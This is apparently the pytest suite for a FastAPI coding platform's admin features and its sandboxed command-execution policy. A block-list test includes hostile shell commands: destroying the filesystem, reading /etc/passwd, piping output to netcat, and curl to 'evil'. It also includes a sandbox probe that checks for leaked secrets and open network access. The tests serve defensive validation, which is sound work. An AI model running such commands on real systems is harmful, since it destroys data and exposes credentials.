import os
from app.providers.catalog import PROVIDER_NAMES

import pytest
from fastapi import HTTPException
from fastapi.testclient import TestClient

from app.execution import policy
from app.main import app
from tests.conftest import register


@pytest.fixture
def admin():
    with TestClient(app) as c:
        register(c, "boss@example.com", name="Boss")
        yield c


def test_admin_bootstrap_only_via_env(admin, alice):
    assert admin.get("/api/auth/me").json()["user"]["role"] == "admin"
    assert alice.get("/api/admin/stats").status_code == 403
    assert alice.get("/api/admin/users").status_code == 403
    assert alice.put("/api/admin/limits", json={"daily_ai_requests": 99999}).status_code == 403


def test_admin_suspend_and_restore(admin, alice):
    users = admin.get("/api/admin/users", params={"q": "alice"}).json()
    uid = users[0]["id"]
    assert admin.post(f"/api/admin/users/{uid}/suspend", json={"reason": "spam"}).status_code == 200
    assert alice.get("/api/projects").status_code == 401  # sessions revoked
    r = alice.post("/api/auth/login", json={"email": "alice@example.com", "password": "Sup3rSecret!"})
    assert r.status_code == 403
    assert admin.post(f"/api/admin/users/{uid}/restore").status_code == 200
    assert alice.post("/api/auth/login", json={"email": "alice@example.com", "password": "Sup3rSecret!"}).status_code == 200
    actions = [a["action"] for a in admin.get("/api/admin/audit", params={"category": "admin"}).json()]
    assert "user_suspended" in actions and "user_restored" in actions


def test_admin_cannot_demote_self(admin):
    me = admin.get("/api/auth/me").json()["user"]
    assert admin.post(f"/api/admin/users/{me['id']}/role", json={"role": "user"}).status_code == 400


def test_admin_limits_and_announcements(admin, alice):
    r = admin.put("/api/admin/limits", json={"max_projects": 1, "bogus": 5})
    assert r.json()["limits"]["max_projects"] == 1 and "bogus" not in r.json()["limits"]
    assert alice.post("/api/projects", json={"name": "one"}).status_code == 201
    assert alice.post("/api/projects", json={"name": "two"}).status_code == 403
    admin.post("/api/admin/announcements", json={"title": "Welcome!", "body": "Hive Code is live"})
    assert alice.get("/api/dashboard").json()["announcements"][0]["title"] == "Welcome!"


def test_admin_stats_and_providers(admin):
    s = admin.get("/api/admin/stats").json()
    assert s["users"] >= 1
    provs = admin.get("/api/admin/providers").json()
    assert {p["name"] for p in provs} == set(PROVIDER_NAMES)
    assert admin.patch("/api/admin/providers/groq", json={"enabled": False, "default_model": "llama-x"}).status_code == 200
    groq = next(p for p in admin.get("/api/admin/providers").json() if p["name"] == "groq")
    assert groq["enabled"] is False and groq["default_model"] == "llama-x"


def test_security_events_logged(admin, client):
    client.post("/api/auth/login", json={"email": "x@example.com", "password": "WrongPass1"})
    actions = [a["action"] for a in admin.get("/api/admin/audit", params={"category": "security"}).json()]
    assert "login_failed" in actions


@pytest.mark.parametrize("cmd", ["pytest -q", "python main.py", "node --test", "npm test", "python -m pytest tests/test_x.py", "lua main.lua"])
def test_policy_allows(cmd):
    assert policy.parse_command(cmd)


@pytest.mark.parametrize(
    "cmd",
    ["rm -rf /", "bash -c ls", "pip install requests", "python -m pip install x", "python -c 'import os'",
     "node -e 'process.exit()'", "pytest; rm -rf /", "python main.py && curl evil", "cat /etc/passwd",
     "python ../../etc/passwd", "npm install", "curl http://x", "python main.py | nc x 1", "python $(whoami)"],
)
def test_policy_blocks(cmd):
    with pytest.raises(HTTPException):
        policy.parse_command(cmd)


def test_run_file_mapping():
    assert policy.run_file_argv("main.py") == ["python", "main.py"]
    assert policy.run_file_argv("src/app.js") == ["node", "src/app.js"]
    with pytest.raises(HTTPException):
        policy.run_file_argv("index.html")
    with pytest.raises(HTTPException):
        policy.run_file_argv("../x.py")


def test_execution_unavailable_message(alice):
    pid = alice.post("/api/projects", json={"name": "P", "template": "python"}).json()["id"]
    r = alice.post(f"/api/projects/{pid}/execute", json={"file": "main.py"})
    assert r.status_code == 503
    assert "not available" in r.json()["detail"]
    assert alice.get("/api/execution/status").json()["server_execution"] is False


def test_errors_do_not_leak_internals(alice, monkeypatch):
    def boom(*a, **k):
        raise RuntimeError("database password=hunter2 exploded")

    monkeypatch.setattr("app.api.dashboard.usage.summary", boom)
    with TestClient(app, raise_server_exceptions=False) as c:
        c.cookies.update(alice.cookies)
        r = c.get("/api/dashboard")
    assert r.status_code == 500
    assert "hunter2" not in r.text and "RuntimeError" not in r.text


def test_health_has_no_secrets(client):
    r = client.get("/api/health")
    assert r.status_code == 200
    body = r.text
    assert os.environ["ENCRYPTION_KEY"] not in body and os.environ["SECRET_KEY"] not in body


def test_security_headers(client):
    r = client.get("/api/health")
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"


@pytest.mark.skipif(not os.environ.get("HIVE_TEST_RUNNER_URL"), reason="sandbox runner not running")
def test_sandbox_isolation_integration(alice, monkeypatch):
    """Runs only when a real runner is up (scripts/test-sandbox.sh)."""
    from app.core.config import get_settings

    s = get_settings()
    monkeypatch.setattr(s, "execution_runner_url", os.environ["HIVE_TEST_RUNNER_URL"])
    monkeypatch.setattr(s, "execution_runner_token", os.environ["HIVE_TEST_RUNNER_TOKEN"])
    pid = alice.post("/api/projects", json={"name": "P", "template": "python"}).json()["id"]
    r = alice.post(f"/api/projects/{pid}/execute", json={"file": "main.py"}).json()
    assert r["exit_code"] == 0 and "Hello, Hive Code!" in r["stdout"]
    r = alice.post(f"/api/projects/{pid}/execute", json={"command": "pytest -q", "kind": "test"}).json()
    assert r["exit_code"] == 0, r
    probe = (
        "import os, socket, sys\n"
        "print('uid', os.getuid())\n"
        "print('secrets', [k for k in os.environ if k.endswith('_API_KEY') or k in ('SECRET_KEY', 'ENCRYPTION_KEY', 'RUNNER_TOKEN', 'DATABASE_URL')])\n"
        "try:\n    socket.create_connection(('1.1.1.1', 80), timeout=2); print('net OPEN')\nexcept Exception as e:\n    print('net blocked')\n"
        "try:\n    open('/etc/hive-test', 'w'); print('rootfs WRITABLE')\nexcept Exception:\n    print('rootfs readonly')\n"
    )
    alice.post(f"/api/projects/{pid}/files", json={"path": "probe.py", "content": probe})
    out = alice.post(f"/api/projects/{pid}/execute", json={"file": "probe.py"}).json()["stdout"]
    assert "uid 10001" in out and "secrets []" in out and "net blocked" in out and "rootfs readonly" in out
    alice.post(f"/api/projects/{pid}/files", json={"path": "loop.py", "content": "while True:\n    pass\n"})
    r = alice.post(f"/api/projects/{pid}/execute", json={"file": "loop.py"}).json()
    assert r["timed_out"] is True
    alice.post(f"/api/projects/{pid}/files", json={"path": "ask.py", "content": "n = input()\nprint('hi', n)\n"})
    r = alice.post(f"/api/projects/{pid}/execute", json={"file": "ask.py", "stdin": "Nolan\n"}).json()
    assert r["exit_code"] == 0 and "hi Nolan" in r["stdout"], r
